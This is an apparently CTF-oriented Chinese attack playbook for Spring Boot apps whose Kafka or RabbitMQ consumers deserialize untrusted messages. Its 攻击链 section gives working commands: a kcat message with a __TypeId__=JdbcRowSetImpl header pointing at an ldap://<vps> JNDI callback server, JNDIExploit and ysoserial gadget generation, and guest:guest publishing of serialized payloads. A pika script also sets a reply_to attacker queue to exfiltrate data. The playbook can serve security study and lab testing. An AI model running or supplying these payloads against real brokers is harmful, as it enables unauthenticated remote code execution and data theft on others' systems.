---
title: Spring Boot消息中间件反序列化面：Kafka类型头与RabbitMQ AMQP
categories: ["web"]
topics: ["spring-kafka", "JsonDeserializer", "RabbitMQ AMQP", "Java反序列化"]
signals: ["__TypeId__", "spring.json.trusted.packages", "application/x-java-serialized-object", "Reply-To", "9092"]
load_when: 目标为Spring Boot且依赖spring-kafka/spring-amqp，或流量与配置中出现__TypeId__、x-java-serialized-object、9092/5672端口暴露时
---

# Spring Boot消息中间件反序列化面：Kafka类型头与RabbitMQ AMQP

> **适用版本**：spring-kafka 2.1–3.x、spring-amqp 2.x–3.x、Spring Boot 2.x/3.x；JDK 8–21（JNDI 利用受 JDK 补丁级别限制）
> **最后更新**：2026-12-06
> **覆盖**：Kafka `JsonDeserializer` 的类型头信任模型、`ErrorHandlingDeserializer` 的盲区、未授权 Kafka 的消息注入、RabbitMQ `SimpleMessageConverter` 的 Java 原生反序列化、Spring AMQP 的 replyTo/headers 注入、本地 broker 复现环境
> **参考**：见文末。标注【需实测】的结论本机未验证（本机无 docker，无法起 broker）

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：仓库或 fat jar 中出现 `spring-kafka` / `spring-rabbit`，且消费者把消息反序列化成**具体实体类**（不是 `Message<?>`、`String`、`byte[]`），同时 broker 端口对攻击者可达。此时"消息体"就是攻击者可控的反序列化输入，broker 的认证强度直接决定能否投递。

**5 分钟命令清单**

```bash
# 1) 端口：9092 Kafka(PLAINTEXT) / 2181 ZooKeeper / 5672+15672 RabbitMQ
nmap -Pn -p9092,9093,2181,5672,15672,8080,8081 <target>
# 2) 依赖与配置（拿到 fat jar 时）
unzip -l app.jar | grep -Ei 'spring-kafka|spring-rabbit|kafka-clients|amqp-client'
unzip -p app.jar BOOT-INF/classes/application.properties | grep -nEi 'kafka|rabbit|deserial|trusted'
# 3) Kafka 未授权：拉 metadata + 列 topic（能出 topic 名即是无认证）
kcat -b <target>:9092 -L
kafka-topics.sh --bootstrap-server <target>:9092 --list
# 4) ZooKeeper 未授权（ZK 架构的老集群，常与 Kafka 同机）
echo ruok | nc -w2 <target> 2181; echo srvr | nc -w2 <target> 2181
# 5) RabbitMQ 管理面：默认口令与队列枚举
curl -s -u guest:guest http://<target>:15672/api/overview | head -c 400
curl -s -u guest:guest 'http://<target>:15672/api/queues/%2F' | python -c 'import sys,json;[print(q["name"]) for q in json.load(sys.stdin)]'
# 6) 谁在消费什么（定位"可投递的目标 topic"）
kafka-consumer-groups.sh --bootstrap-server <target>:9092 --list
kafka-consumer-groups.sh --bootstrap-server <target>:9092 --describe --group <gid>
```

**判读表**

| 现象 | 推断 |
| --- | --- |
| `kcat -L` 直接返回 brokers/topics/partitions | 9092 是 PLAINTEXT 无认证，可任意消费与生产【需实测确认 ACL】 |
| `kafka-topics.sh --list` 成功且存在业务 topic | 攻击面为"生产者投毒"，无需打 Web 漏洞 |
| `spring.kafka.consumer.value-deserializer` 为 `JsonDeserializer` 且无 target type | `__TypeId__` 头可能直接决定实例化类，最高危配置 |
| 配置里 `spring.json.trusted.packages=*` 或 `com.*` | 信任包检查形同虚设 |
| 使用了 `ErrorHandlingDeserializer` 包住 `JsonDeserializer` | 异常被吞，但副作用（JNDI、getter）已执行，只能盲打 |
| `spring.rabbitmq.template.message-converter` 未配置 | Spring Boot 默认给 `SimpleMessageConverter`，吃 `x-java-serialized-object` |
| `@RabbitListener` 方法有返回值且消息带 `Reply-To` | 服务端按消息里的 replyTo 回投，可打数据外带/二次投递 |
| 15672 可访问且 `guest:guest` 登录成功 | 可用 HTTP API 直接 publish 任意 queue，绕开 AMQP 权限细节 |

**第二信号**：目标只暴露 8080，broker 在内网。此时入口仍是 Web——从 `/actuator/env` 读 `spring.kafka.bootstrap-servers` 定位内网 broker，或借 SSRF／上传把消息投进去；只扫端口会漏判。

**组件-端口速查**

- Kafka broker：9092（PLAINTEXT）、9093（CONTROLLER）、9094（常见的自定义 SASL_SSL 监听器）
- ZooKeeper（ZK 架构）：2181，`ruok`/`srvr`/`mntr` 四字命令可探活
- RabbitMQ：5672（AMQP 0-9-1）、15672（management HTTP API）、15692（Prometheus）
- Spring Boot Actuator：`env` / `configprops` / `heapdump` 是高价值端点

**版本速查（同一份代码，版本不同攻击面不同）**

| 版本线索 | 关键差异 | 对攻击的影响 |
| --- | --- | --- |
| spring-kafka < 2.1 | 无 trusted packages 概念 | 头里的类名无条件实例化 |
| spring-kafka 2.1+ | 引入 `trustedPackages` | 默认 `*`，仍然全放行 |
| spring-kafka 2.8+ | `ErrorHandlingDeserializer` 普及 | 异常被吞，只能盲打 |
| spring-amqp 2.1+ | `AllowedListDeserializingMessageConverter` | 白名单默认空 = 不限制 |
| Spring Boot 3.x | Actuator `show-values` 可关脱敏 | `/actuator/env` 可能直接给明文 |

## 核心知识点

### 1. Kafka 侧谁决定"反序列化成什么类"

`JsonDeserializer` 实例化目标类有两条来源：配置时给定的 target type，或消息头里的类型信息（`__TypeId__`，键/值分别是 `__KeyTypeId__`、`__ContentTypeId__`）。选择由 `Jackson2JavaTypeMapper.TypePrecedence` 控制，默认 `INFERRED`——**只要配了 target type，头就被忽略**。所以"能不能吃 `__TypeId__`"必须实测，不能看到 `JsonDeserializer` 就下结论【文档】。

- 无 target type（`new JsonDeserializer<>()` 或只配 `spring.json.value.default.type` 缺失）时，头是唯一来源，等价于"消息发送方指定类名"。
- 显式设 `typePrecedence=TYPE_ID` 时，即使配了 target type 也优先信头，属于高危写法。
- `spring.json.use.type.headers=false` 可关闭头解析，是修复手段之一。
- 记住 Kafka 的 header 是**消息头**而不是 HTTP 头：`kcat -H` 或 Java `ProducerRecord` 的 `headers` 均可写入，与消息体分离，WAF 看不到。
- 头里给的是**全限定类名**（如 `com.example.Foo`），不是别名；类不存在会抛 `ClassNotFoundException`，正好可用来探测目标 classpath。
- `__ContentTypeId__` 只在把消息反序列化成多态容器（`List`/`Map`）时才编码容器本身，元素类型仍来自 `__TypeId__`，分析时要两个头一起看。
- `TypePrecedence` 是枚举（`INFERRED` / `TYPE_ID`），有的项目在 `JsonDeserializer` 构造后调 `setTypeMapper` 自定义映射，这时"默认值"不再适用，必须读代码而不是读文档。

### 2. 信任包检查的边界

`spring.kafka.consumer.properties.spring.json.trusted.packages`（对应 `JsonDeserializer#addTrustedPackages`）默认是 `*`，即信任任意包【文档，具体版本默认值需核实】。检查发生在拿到类名之后、实例化之前，只校验**包名字符串**：

- `*` → 全部放行；`com.example` 只放行以该前缀开头的包。
- 该检查拦不住"可信类内部的嵌套多态"：若目标类里有 `Object` 字段且 ObjectMapper 开了 default typing，攻击者仍可在 JSON 体内用 `@class` 指定实现类。
- `com.sun.rowset.JdbcRowSetImpl`、`org.springframework.jndi.JndiObjectFactoryBean` 都落在 `com.sun.*` / `org.springframework.*`，所以把 `trusted.packages` 设成 `com.sun.*,org.springframework.*` 是自毁式配置。

### 3. `ErrorHandlingDeserializer` 不是安全边界

它的语义是"反序列化抛异常时不要杀掉 consumer"，把异常包装进 `DeserializationException` 交给错误处理器/死信。**副作用已经发生**：JNDI 查询已发出、setter 已调用、静态初始化块已执行。因此：

- 打 JNDI/DNSLog 型链路时，包装器只影响回显，不影响触发。
- 打"读文件后写入响应"型链路时才需要 listener 真正执行，包装器会让它变成盲打——此时应改找能被 getter/`toString` 触发的链。
- 配置键：`spring.kafka.consumer.value-deserializer=org.springframework.kafka.support.serializer.ErrorHandlingDeserializer` + `spring.deserializer.value.delegate.class=...JsonDeserializer`。

### 4. 未授权 Kafka = 任意投递 = 消费端反序列化

9092 在 `PLAINTEXT` 监听器上默认无认证。攻击链不是"读 Kafka 里的数据"而是**"往消费者嘴里塞消息"**：

- 生产需要 topic 存在，或 broker 开了 `auto.create.topics.enable`（很多发行版默认 true）。
- `kcat -P` 可带自定义头，正好构造 `__TypeId__`。
- 若消费端是 `JsonDeserializer` + trust-all，则整条链只需"网络可达 + topic 名"，无需任何 Web 漏洞。
- 反向也有价值：直接 `-C` 消费业务 topic 常能捞到明文凭据、内部 URL、flag。

### 5. RabbitMQ：`content_type` 决定走哪条反序列化路径

Spring Boot 在没有任何 `MessageConverter` bean 时给 `RabbitTemplate` 装配 `SimpleMessageConverter`。它的 `fromMessage` 分支【文档】：

- `text/*` → 按 charset 转 `String`；
- `application/x-java-serialized-object` → `SerializationUtils.deserialize(body)`，即 **`ObjectInputStream.readObject()`**；
- `application/json` → `byte[]` 透传（除非换成 `Jackson2JsonMessageConverter`）。

因此"能 publish 到这个 queue"就等价于"能让目标 JVM 执行 `readObject`"。前提只有两个：queue 存在，且被 `@RabbitListener` 消费；方法参数类型是 `Serializable` 实体或 `Object`。spring-amqp 2.1+ 的 `AllowedListDeserializingMessageConverter` 提供 `setAllowedListPatterns` 白名单，**默认空 = 不限制**，需核实目标版本是否设置了它。

- `content_type` 缺失时 `SimpleMessageConverter` 走 `byte[]` 分支，**不反序列化**；投递时必须显式带 `application/x-java-serialized-object`，这是最容易漏的一步。
- `Jackson2JsonMessageConverter` 的 `__TypeId__` 由 `DefaultJackson2JavaTypeMapper` 解析，其 trusted packages 默认值与 spring-kafka 的 `JsonDeserializer` 不一定一致，两个框架要分别核实。
- `RabbitAdmin` 会自动声明 queue/exchange；若声明的参数（durable/ttl/arguments）与已存在队列冲突，消费者启动即失败，通道根本打不通。

```bash
# 先用文本消息验证"能不能投递成功"，再上 payload
curl -s -u guest:guest -X POST http://<t>:15672/api/exchanges/%2F/amq.default/publish \
  -H 'content-type: application/json' \
  -d '{"properties":{"content_type":"text/plain"},"routing_key":"<queue>","payload":"ping","payload_encoding":"string"}'
# 期望 {"routed":true}；false 表示 routing key 没匹配到任何绑定
```

### 6. Spring AMQP 的 `Reply-To` 与 headers 注入

请求/响应模式下，容器回复的目的地取自**消息属性里的 `replyTo`**（AMQP basic property `Reply-To`），代码不做来源校验。后果：

- 攻击者 publish 一条带 `replyTo=attacker_queue` 的消息，监听器返回值就会被打进攻击者可控的队列 → 数据外带，绕开"只能读不能写"的权限错觉。
- 若 `replyTo` 指向另一个会被 `readObject` 的 queue，可形成二次投递放大器。
- `headers` 里还有 `__TypeId__`（JSON converter 用）、`amqp_*`、`x-death`、`x-delay` 等被框架解释的键，属于"框架把 header 当配置用"的经典注入面。
- 生产端限制：能写 `amq.default` exchange 或持有 `rabbitmqadmin` 账号时，才谈得上自由构造。

## 攻击链与解题流程

### Step 1 · 摸清 broker 与消费者

**目的**：确认"能不能投递"以及"投给哪个 topic/queue"。
**命令**：
```bash
kcat -b <target>:9092 -L | head -40
kafka-consumer-groups.sh --bootstrap-server <target>:9092 --describe --all-groups
curl -s -u guest:guest 'http://<target>:15672/api/queues/%2F?columns=name,consumers,messages'
```
**前提**：9092 / 15672 对攻击者可达；无需任何凭据（Kafka 侧）。
**失败分支**：`-L` 超时或返回 `SASL` 相关错误 → 有认证，改走 Web 漏洞拿到内网投递能力；`guest` 被拒（`ACCESS_REFUSED`，guest 默认仅 loopback）→ 找配置里泄漏的其他账号。

### Step 2 · 判定反序列化入口类型

**目的**：区分"JSON 类型头"和"Java 原生流"两条完全不同的打法。
**命令**：
```bash
unzip -p app.jar BOOT-INF/classes/application.yml | grep -nA3 -Ei 'consumer:|rabbitmq:'
grep -rn 'JsonDeserializer\|SimpleMessageConverter\|Jackson2JsonMessageConverter' --include=*.java .
```
**前提**：拿到 jar 或源码（CTF 常给）。
**失败分支**：只有 `StringDeserializer`/`ByteArrayDeserializer` → 反序列化在业务代码里（如手动 `objectMapper.readValue`），改看 controller；`Jackson2JsonMessageConverter` 且 mapper 未开 default typing → 只能走 setter 注入的 gadget（`JdbcRowSetImpl` 这类），`TemplatesImpl` 基本不可用。

### Step 3 · 打通投递通道

**目的**：把构造好的消息真正塞进消费者。
**命令**：
```bash
# Kafka：带类型头生产
printf '%s' '{"dataSourceName":"ldap://<vps>:1389/Basic/TomcatEcho","autoCommit":true}' \
  | kcat -b <target>:9092 -t <topic> -P -H '__TypeId__=com.sun.rowset.JdbcRowSetImpl'
# RabbitMQ：HTTP API 发布序列化流（base64）
curl -s -u guest:guest -X POST http://<target>:15672/api/exchanges/%2F/amq.default/publish \
  -H 'content-type: application/json' \
  -d "{\"properties\":{\"content_type\":\"application/x-java-serialized-object\"},\"routing_key\":\"<queue>\",\"payload\":\"$(base64 -w0 payload.ser)\",\"payload_encoding\":\"base64\"}"
```
**前提**：topic/queue 名已知；broker 允许匿名生产；queue 有活跃消费者（否则消息只是躺在队列里）。
**失败分支**：`kcat` 报 `UNKNOWN_TOPIC_OR_PART` → 自动建 topic 被关，换已有 topic；HTTP API 返回 `{"routed":false}` → routing key 与 queue 不匹配，先 `GET /api/bindings` 查绑定。

### Step 4 · 选择 gadget 与 JDK 分支

**目的**：在目标 classpath/JDK 约束下拿到代码执行或至少 DNS 出网。
**命令**：
```bash
# 先验通道：只做 JNDI 回连，成本最低
java -jar JNDIExploit-1.4-SNAPSHOT.jar -i <vps> -p 1389
# 目标 JDK >= 8u191 时改用本地 factory（Tomcat EL / Groovy / BeanFactory）
java -jar ysoserial.jar CommonsBeanutils1 '<cmd>' > payload.ser
```
**前提**：目标 JDK 8u191 以下可直接远程加载；更高版本需要 classpath 里有可用的本地 gadget。
**失败分支**：只看到 DNS/HTTP 回连但没有命令结果 → `trustURLCodebase=false` 生效，换本地 gadget；`ClassNotFoundException` 说明 gadget 依赖不在目标 classpath，按目标 `BOOT-INF/lib` 里的库重挑。

### Step 5 · 触发与结果回收

**目的**：确认执行并取回 flag/回显。
**命令**：
```bash
# 观察消费是否推进、是否进死信
kafka-consumer-groups.sh --bootstrap-server <target>:9092 --describe --group <gid>
curl -s -u guest:guest 'http://<target>:15672/api/queues/%2F/<queue>' | grep -E 'messages|consumers'
```
**前提**：Step 3 已投递成功；消费者在线。
**失败分支**：`LAG` 不降且无异常日志 → 消息进了错误处理器（DLT），改查 `<topic>.DLT`；执行成功但无回显 → 用带外通道（DNS/HTTP）或写文件到静态目录。

## 常见变体与绕过

- **只配了 default type**：`spring.json.value.default.type=com.x.Foo` 时头被忽略，但 `Foo` 里的多态字段仍可能被 `@class` 接管（取决于 ObjectMapper 的 default typing）。
- **Kafka Streams**：`JsonSerde` 同样使用 `Jackson2JavaTypeMapper`，Serde 配置里的 trusted packages 常被漏配。
- **Spring Cloud Stream**：`spring.cloud.stream.kafka.streams.binder.configuration.*` 会把 `spring.json.trusted.packages` 透传下去，容易在 binder 层被设成 `*`。
- **RabbitMQ 死信链**：`x-death` 记录的消息被 DLT 消费者二次反序列化，等于给了一条"延迟触发"路径。
- **`@RabbitListener` 参数是 `Message<?>`**：不解序列化，攻击面消失；只有 `byte[]`/实体/`Object` 才有戏。
- **`AllowedListDeserializingMessageConverter` 白名单**：一旦配置了 pattern，需要找白名单包内的 gadget（如 `org.springframework.*` 常被整体放行）。
- **管理面代替 AMQP**：15672 的 `/api/exchanges/%2F/amq.default/publish` 常常在 AMQP 端口被防火墙挡住时仍然可用。
- **Kafka 的 `__KeyTypeId__`**：key 反序列化器若也是 `JsonDeserializer` 且 trust-all，等于第二条投递路径，容易被忽略。
- **事务/幂等生产者**：开 `enable.idempotence` 时部分老版本客户端会拒收自定义 header，改用最小 Java producer 重试。
- **`trusted.packages` 写成 `com.*`**：在 spring-kafka 的实现里 `*` 视作通配，等于全放行，常见于"以为配了白名单"的项目。
- **消息体是 JSON 字符串而非对象**：`JsonDeserializer` 对 `String` 走字面量解析，构造 gadget 前先确认 `spring.json.value.default.type` 是否会把字符串再解一层。
- **监听器抛异常触发重试**：`DefaultErrorHandler` 默认重试若干次，payload 会被重复执行，注意别把自己的 DNSLog/回连打到过载。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本/来源 | 用途 | 备注 |
| --- | --- | --- | --- |
| kcat | 1.7.x（edenhill/kcat） | 列 metadata、消费、带 header 生产 | 替代 `kafka-console-*`，镜像小 |
| kafka-clients | 与目标 spring-kafka 对齐（2.8+/3.x） | 编写最小 producer 复现 | 版本错配会报 `UnsupportedVersionException` |
| spring-kafka | 2.1–3.x | 复现消费端 | 3.x 需要 Boot 3 / JDK 17 |
| spring-amqp | 2.x–3.x | 复现 `SimpleMessageConverter` 分支 | 注意 `AllowedListDeserializingMessageConverter` |
| ysoserial | 0.0.6-SNAPSHOT | 生成 `readObject` gadget | 需与目标 JDK/依赖匹配 |
| JNDIExploit / rogue-jndi | 1.4 / 最新 | LDAP 回连与本地 factory 兜底 | 仅内网自建环境使用 |
| docker + compose | 24.x / v2 | 起本地 broker | 本机无 docker，下述片段【需实测】 |

**模板 A：本地 broker（compose）**

```yaml
# docker-compose.yml —— 本机无 docker，未实测；tag 需核实
services:
  kafka:
    image: bitnami/kafka:3.6
    ports: ["9092:9092"]
    environment:
      KAFKA_CFG_NODE_ID: "0"
      KAFKA_CFG_PROCESS_ROLES: "controller,broker"
      KAFKA_CFG_CONTROLLER_QUORUM_VOTERS: "0@kafka:9093"
      KAFKA_CFG_LISTENERS: "PLAINTEXT://:9092,CONTROLLER://:9093"
      KAFKA_CFG_ADVERTISED_LISTENERS: "PLAINTEXT://127.0.0.1:9092"
      KAFKA_CFG_LISTENER_SECURITY_PROTOCOL_MAP: "CONTROLLER:PLAINTEXT,PLAINTEXT:PLAINTEXT"
      KAFKA_CFG_AUTO_CREATE_TOPICS_ENABLE: "true"
  rabbitmq:
    image: rabbitmq:3.13-management
    ports: ["5672:5672", "15672:15672"]
# 起来后：kcat -b 127.0.0.1:9092 -L ；curl -u guest:guest localhost:15672/api/overview
```

**模板 B：最小 RabbitMQ 投递（Python + pika）**

```python
import pika, pathlib
conn = pika.BlockingConnection(pika.ConnectionParameters("127.0.0.1", 5672,
        credentials=pika.PlainCredentials("guest", "guest")))
ch = conn.channel()
ch.queue_declare(queue="task.queue", durable=True)
body = pathlib.Path("payload.ser").read_bytes()          # ysoserial 输出
ch.basic_publish(exchange="", routing_key="task.queue", body=body,
                 properties=pika.BasicProperties(
                     content_type="application/x-java-serialized-object",
                     reply_to="attacker.queue"))           # 顺手试 Reply-To 注入
conn.close()
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 以为配了 target type 仍会读 `__TypeId__` | 投递后无任何反应，日志干净 | 发一条 `__TypeId__=java.lang.NoSuchX`，看是否抛 `ClassNotFoundException`；不抛即头被 `INFERRED` 忽略 |
| 把 `trusted.packages` 当强白名单 | 明明设了 `com.example` 仍被打 | 读实际生效值：`/actuator/configprops` 或启动日志里的 `JsonDeserializer` 配置 |
| 用 `ErrorHandlingDeserializer` 判定"没打通" | 无异常栈，但 DNSLog 已收到请求 | 起 `nc -lvv 1389` 或 DNSLog，以带外为准 |
| RabbitMQ 发到不存在的 queue | HTTP API 返回 `routed:false`，无报错 | `GET /api/bindings/%2F` 确认 queue 存在与绑定 |
| 忘记 base64 编码 | 管理端提示 JSON 解析错误或消息体被当文本 | 加 `"payload_encoding":"base64"` 并核对 `payload` 无换行 |
| gadget 与目标 JDK 不匹配 | 消费端 `InvalidClassException: local class incompatible` | 用目标 JDK 的 `serialVersionUID`/依赖版本重生成 payload |
| 忽略 key 反序列化器 | value 打了没反应，key 才是 `JsonDeserializer` | 查 `spring.kafka.consumer.key-deserializer` 与 `__KeyTypeId__` |
| 用 `guest` 远程连 5672 | `ACCESS_REFUSED - login was refused` | 查 `loopback_users`；改用 15672 API 或已有账号 |
| 投递时漏了 `content_type` | 消费端得到 `byte[]`，方法参数绑定失败或为 null | 抓包看 AMQP basic properties 里有没有 `content-type` |
| 用 `text/plain` 发 Java 序列化流 | 消息被当字符串，出现乱码或 `InvalidClassException` | 核对 `content_type` 与 payload 是否真是 `ObjectOutputStream` 产物 |
| 忽略错误处理器的重试 | 同一 payload 被执行多次，DNSLog 重复回连 | 观察消费组 lag 是否反复回升，并确认重试次数配置 |
| 用 `--from-beginning` 重放历史消息 | 把旧 payload 又打了一遍，误判为"漏洞很稳定" | 记录 offset，只在需要时 `-o` 指定起始位点 |

## 进阶方向

- 研究 `Jackson2JavaTypeMapper` 的 `TypePrecedence` 在 spring-kafka 各小版本间的默认值变化，建立版本-默认值对照表。
- 追踪 `AllowedListDeserializingMessageConverter` 的 pattern 语义（是否匹配全限定名、是否支持通配），评估"白名单内的可利用类"。
- 关注 Kafka 侧的 ACL/`SASL/PLAIN` 误配：`allow.everyone.if.no.acl.found=true` 是常见"看似有认证实际全开"的坑。
- 结合 `@RabbitListener` 的 `concurrency` 与 `prefetch`，评估投递放大与 DoS 边界。
- 把"能不能吃 `__TypeId__`"做成版本矩阵：`JsonDeserializer` 的 `TypePrecedence` 默认值、`trustedPackages` 默认值、`ErrorHandlingDeserializer` 的异常包装方式，三条各版本对照。
- 分析 `KafkaMessageListenerContainer` 的 `ackMode` 与错误处理器组合，判断投毒后消息是被重试、跳过还是进 DLT，这决定利用的可靠性。
- 练习在只有 `ByteArrayDeserializer` 的场景里找业务层的二次反序列化（如手动 `readObject`、`Hessian`、`Fastjson`），这类入口 WAF 与 broker 都看不见。
- 记录 `kcat` 与 `kafka-clients` 版本对自定义 header 的兼容性，避免把"客户端不支持"误判成"broker 拒绝"。
- 关注 `JsonDeserializer` 与 `Jackson2JsonMessageConverter` 在"缺省 ObjectMapper"上的差异：前者常用 `JacksonUtils.enhancedObjectMapper()`，后者可被业务注入自定义 mapper，gadget 可用面完全不同。
- 把 broker 侧配置也纳入面：`auto.create.topics.enable`、`allow.everyone.if.no.acl.found`、`listeners` 的 `PLAINTEXT` 与否，决定"投递"这一步的难易。

**最后的自检四问**

1. 我投的消息真的到了消费者进程，而不是躺在队列里？（看 lag / `consumers` 数）
2. 目标走的到底是 JSON 类型头还是 Java 原生流？（决定 payload 形态，别混）
3. 我的回连是被"反序列化阶段"触发的，还是被"监听器执行"触发的？（决定要不要回显）
4. 这次利用是否可重复？重试次数、DLT、offset 重放会不会让我重复执行？

## 参考来源

1. Spring for Apache Kafka Reference — https://docs.spring.io/spring-kafka/reference/（访问于 2026-12-06）
2. JsonDeserializer Javadoc — https://docs.spring.io/spring-kafka/api/org/springframework/kafka/support/serializer/JsonDeserializer.html（访问于 2026-12-06）
3. Spring Boot Common Application Properties（Kafka/RabbitMQ 段） — https://docs.spring.io/spring-boot/appendix/application-properties/index.html（访问于 2026-12-06）
4. Spring AMQP Reference — https://docs.spring.io/spring-amqp/reference/（访问于 2026-12-06）
5. SimpleMessageConverter Javadoc — https://docs.spring.io/spring-amqp/api/org/springframework/amqp/support/converter/SimpleMessageConverter.html（访问于 2026-12-06）
6. RabbitMQ Management HTTP API — https://www.rabbitmq.com/docs/management（访问于 2026-12-06）
7. edenhill/kcat — https://github.com/edenhill/kcat（访问于 2026-12-06）
8. Apache Kafka Quickstart — https://kafka.apache.org/quickstart（访问于 2026-12-06）
9. JNDI/LDAP trustURLCodebase 说明 — https://docs.oracle.com/javase/8/docs/technotes/guides/jndi/jndi-ldap-gl.html（访问于 2026-12-06）
